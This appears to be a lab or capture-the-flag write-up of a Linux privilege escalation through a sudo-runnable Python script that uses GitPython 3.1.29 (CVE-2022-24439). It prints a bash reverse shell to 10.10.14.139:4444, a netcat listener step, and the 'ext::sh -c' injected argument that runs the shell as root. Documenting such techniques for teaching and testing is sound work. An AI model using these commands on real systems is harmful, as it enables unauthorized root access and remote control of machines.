---
icon: terminal
---

# Sudo (GitPython) - Linux Privilege Escalation

By running the `sudo -l` command, we discover that we can run a script as **root**.

<figure><img src="../../.gitbook/assets/image (1470).png" alt=""><figcaption></figcaption></figure>

A vulnerable version of the Git library, identified by the `clone_from` function, is present. By displaying the list of Python packages with `pip3 list`, we notice that **GitPython 3.1.29** is installed, a version known for vulnerability **CVE-2022-24439**, which allows arbitrary code execution. This flaw can be exploited as follows:

<figure><img src="../../.gitbook/assets/image (1471).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/gitpython-developers/GitPython/issues/1515" %}

We will create an exploit script in the temporary directory to get a shell reverse:

```bash
bash -i >& /dev/tcp/10.10.14.139/4444 0>&1
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (1475).png" alt=""><figcaption></figcaption></figure></div>

Then, on our machine, we listen to port 4444 using **netcat**

<figure><img src="../../.gitbook/assets/image (1474).png" alt="" width="502"><figcaption></figcaption></figure>

Finally, we run the binary with **sudo**, adding our payload:

```
ext::sh -c bash% /tmp/shell
```

{% code overflow="wrap" fullWidth="true" %}
```bash
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash% /tmp/shell'
```
{% endcode %}
